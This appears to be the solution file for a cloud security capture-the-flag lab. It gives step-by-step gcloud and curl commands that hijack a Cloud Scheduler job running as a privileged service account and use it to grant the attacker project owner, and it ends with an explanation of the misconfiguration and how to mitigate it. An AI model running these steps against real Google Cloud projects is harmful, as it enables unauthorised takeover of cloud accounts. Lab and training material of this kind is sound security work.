# Solution: gcp-cloudscheduler-002

## Summary

Read the existing victim Cloud Scheduler job (`pl-cs002-victim-job-{suffix}`) which already runs as `target_sa` via `oauthToken`. Update the job's `httpTarget` to call `projects.setIamPolicy` AS `target_sa`, granting `starting_sa` `roles/owner`. Force-run the updated job and read the flag using `starting_sa`'s own newly elevated credentials.

---

## Step 1: Establish Identity and Confirm No Privilege

```bash
# Confirm starting_sa cannot read the flag
gcloud secrets versions access latest --secret=pl-gcp-cloudscheduler-002-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cs002-start@PROJECT_ID.iam.gserviceaccount.com
# Expected: PERMISSION_DENIED
```

---

## Step 2: Discover the Victim Job

```bash
# List Cloud Scheduler jobs — look for ones with privileged oauthToken SAs
gcloud scheduler jobs list --location=REGION --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cs002-start@PROJECT_ID.iam.gserviceaccount.com \
    --format=json | jq '.[].httpTarget.oauthToken.serviceAccountEmail'

# Read the victim job's full configuration
gcloud scheduler jobs describe pl-cs002-victim-job-SUFFIX \
    --location=REGION --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cs002-start@PROJECT_ID.iam.gserviceaccount.com
```

You will see the victim job is configured with `oauthToken.serviceAccountEmail = target_sa`, which you hold `iam.serviceAccounts.actAs` on.

---

## Step 3: Build the setIamPolicy Body

```bash
# Get current project IAM policy
gcloud projects get-iam-policy PROJECT_ID --format=json > /tmp/current_policy.json

# Add starting_sa to roles/owner
STARTING_SA_MEMBER="serviceAccount:pl-prod-cs002-start@PROJECT_ID.iam.gserviceaccount.com"
jq --arg sa "$STARTING_SA_MEMBER" '
    if (.bindings | map(.role) | index("roles/owner")) != null then
        .bindings |= map(
            if .role == "roles/owner" then .members |= (. + [$sa] | unique)
            else . end
        )
    else
        .bindings += [{"role": "roles/owner", "members": [$sa]}]
    end
' /tmp/current_policy.json > /tmp/modified_policy.json

jq -n --argjson p "$(cat /tmp/modified_policy.json)" '{"policy": $p}' > /tmp/setiam_body.json
```

---

## Step 4: Update the Victim Job

```bash
gcloud scheduler jobs update http pl-cs002-victim-job-SUFFIX \
    --location=REGION \
    --project=PROJECT_ID \
    --uri="https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy" \
    --message-body-from-file=/tmp/setiam_body.json \
    --http-method=POST \
    --headers="Content-Type=application/json" \
    --impersonate-service-account=pl-prod-cs002-start@PROJECT_ID.iam.gserviceaccount.com
```

**Note**: The oauthToken SA is not specified in the update — gcloud keeps the existing value. The update only changes `httpTarget.uri`, `httpTarget.httpMethod`, `httpTarget.headers`, and `httpTarget.body`.

**Raw API alternative** (technique minimum):

```bash
ACCESS_TOKEN=$(gcloud auth print-access-token --impersonate-service-account=pl-prod-cs002-start@PROJECT_ID.iam.gserviceaccount.com)
BODY_B64=$(openssl base64 -A < /tmp/setiam_body.json)

curl -X PATCH \
  -H "Authorization: Bearer $ACCESS_TOKEN" \
  -H "Content-Type: application/json" \
  -d "$(jq -n \
    --arg name "projects/PROJECT_ID/locations/REGION/jobs/pl-cs002-victim-job-SUFFIX" \
    --arg uri "https://cloudresourcemanager.googleapis.com/v1/projects/PROJECT_ID:setIamPolicy" \
    --arg sa "pl-prod-cs002-target@PROJECT_ID.iam.gserviceaccount.com" \
    --arg b64 "$BODY_B64" \
    '{name: $name, httpTarget: {uri: $uri, httpMethod: "POST", headers: {"Content-Type": "application/json"}, body: $b64, oauthToken: {serviceAccountEmail: $sa, scope: "https://www.googleapis.com/auth/cloud-platform"}}}')" \
  "https://cloudscheduler.googleapis.com/v1/projects/PROJECT_ID/locations/REGION/jobs/pl-cs002-victim-job-SUFFIX?updateMask=httpTarget"
```

---

## Step 5: Force-Trigger and Verify the IAM Mutation

```bash
# Force-trigger
gcloud scheduler jobs run pl-cs002-victim-job-SUFFIX \
    --location=REGION --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cs002-start@PROJECT_ID.iam.gserviceaccount.com

# Wait ~60s, then verify the IAM mutation
sleep 60

gcloud projects get-iam-policy PROJECT_ID --format=json \
    | jq '.bindings[] | select(.role == "roles/owner") | .members'
```

## Capture the Flag

Read the CTF flag using starting_sa's own (newly elevated) credentials:

```bash
gcloud secrets versions access latest \
    --secret=pl-gcp-cloudscheduler-002-flag \
    --project=PROJECT_ID \
    --impersonate-service-account=pl-prod-cs002-start@PROJECT_ID.iam.gserviceaccount.com
```

---

## Why This Works (Existing-actas Variant)

The key distinction from gcp-cloudscheduler-001 is that **the actAs relationship pre-existed in the environment**. The victim job was legitimately configured by an operator to run as `target_sa`. The attacker did not introduce a new actAs relationship — they exploited one that was already there, requiring only `cloudscheduler.jobs.update` to redirect the job's target.

This models a realistic misconfiguration: a Cloud Scheduler job running as a privileged SA is a standing risk. Any principal with `cloudscheduler.jobs.update` on that job AND `actAs` on the job's SA can weaponize it. Separating `cloudscheduler.jobs.update` and `iam.serviceAccounts.actAs` from the same principal mitigates this — but many operators grant the Cloud Scheduler `roles/cloudscheduler.jobRunner` to service accounts that also have actAs on privileged identities.
